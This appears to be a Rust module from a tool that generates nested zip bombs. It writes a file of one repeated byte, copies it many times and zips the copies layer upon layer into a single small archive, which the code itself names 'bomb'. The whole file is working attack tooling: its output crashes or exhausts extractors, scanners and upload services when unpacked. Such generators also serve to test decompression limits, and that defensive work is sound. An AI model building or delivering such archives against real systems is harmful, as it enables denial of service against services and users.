use indicatif::{ProgressBar, ProgressStyle};
use std::fs::{File, copy, create_dir_all, remove_dir, remove_dir_all, remove_file, rename};
use std::io::{self, BufWriter, Write};
use std::path::{Path, PathBuf};

use walkdir::WalkDir;
use zip::CompressionMethod;
use zip::write::{SimpleFileOptions, ZipWriter};

const UNITS: [&str; 9] = ["B", "KB", "MB", "GB", "TB", "PB", "EB", "ZB", "YB"];

pub fn compress(dir: &Path) -> Result<PathBuf, zip::result::ZipError> {
    let out = dir.with_extension("zip");
    let file = BufWriter::new(File::create(&out)?);
    let mut zip = ZipWriter::new(file);

    // Deflated for universal extractor support (macOS Archive Utility can't do
    // Zstd). Level 9 = max ratio; trivial on the repeated-byte payload.
    let opts = SimpleFileOptions::default()
        .compression_method(CompressionMethod::Deflated)
        .compression_level(Some(9))
        .large_file(true);

    for entry in WalkDir::new(dir) {
        let entry = entry.map_err(io::Error::from)?;
        let path = entry.path();
        let name = path.strip_prefix(dir).unwrap().to_string_lossy();

        if path.is_file() {
            zip.start_file(name, opts)?;
            let mut f = File::open(path)?;
            io::copy(&mut f, &mut zip)?;
        } else if !name.is_empty() {
            zip.add_directory(name, opts)?;
        }
    }
    zip.finish()?;
    Ok(out)
}

pub fn get_layer_path(path: &Path, layer: usize) -> String {
    format!("{}/", path.join(format!("{}", layer)).to_string_lossy())
}

pub fn write(
    path: &Path,
    bytes: usize,
    layers: usize,
    files: usize,
) -> Result<(), Box<dyn std::error::Error>> {
    assert!(layers >= 1, "need >= 1 layer");
    assert!(files >= 1, "need >= 1 file per layer");

    let payload = vec![super::CHARACTER; bytes];

    // One bar for the whole run: every file copy is one tick.
    let total = files as u64 * layers as u64;
    let pb = ProgressBar::new(total);
    // ponytail: static template, unwrap can't fail at runtime.
    pb.set_style(
        ProgressStyle::with_template("[{bar:20}] {pos}/{len} Files")
            .unwrap()
            .progress_chars("##-"),
    );

    // Write payload file once and copy it `files` times.
    let deepest = get_layer_path(path, layers);
    create_dir_all(&deepest)?;
    let first = format!("{}1", deepest);
    File::create(&first)?.write_all(&payload)?;
    pb.inc(1);
    for file in 2..=files {
        copy(&first, format!("{}{}", deepest, file))?;
        pb.inc(1);
    }

    // Walk outward: zip layer N, drop `files` copies into layer N-1, discard
    // the scaffolding (the folder and the loose zip) once it's consumed.
    for layer in (1..layers).rev() {
        let inner = get_layer_path(path, layer + 1);
        let zip = compress(Path::new(&inner))?;
        remove_dir_all(&inner)?;

        let up = get_layer_path(path, layer);
        create_dir_all(&up)?;
        for file in 1..=files {
            copy(&zip, format!("{}{}.zip", up, file))?;
            pb.inc(1);
        }
        remove_file(&zip)?;
    }
    pb.finish();

    // Zip the outermost layer into the single deliverable: <path>.zip.
    let outer = get_layer_path(path, 1);
    let bomb = compress(Path::new(&outer))?;
    remove_dir_all(&outer)?;

    // Append ".zip" rather than with_extension: the latter *replaces* the last
    // dot-segment, mangling dotted dest names (e.g. a "v1.0.0-x" path).
    let mut out = path.as_os_str().to_owned();
    out.push(".zip");
    let out = PathBuf::from(out);
    rename(&bomb, &out)?;
    // ponytail: only removes the working dir if now empty; errors loudly if not.
    remove_dir(path)?;

    Ok(())
}

pub fn format_bytes(bytes: usize) -> String {
    let exp = bytes
        .checked_ilog10() // None for 0
        .map_or(0, |digits| (digits / 3) as usize)
        .min(UNITS.len() - 1);

    if exp == 0 {
        return format!("{bytes} B");
    }

    let value = bytes as f64 / 1000f64.powi(exp as i32);
    format!("{value:.2}{}", UNITS[exp])
}
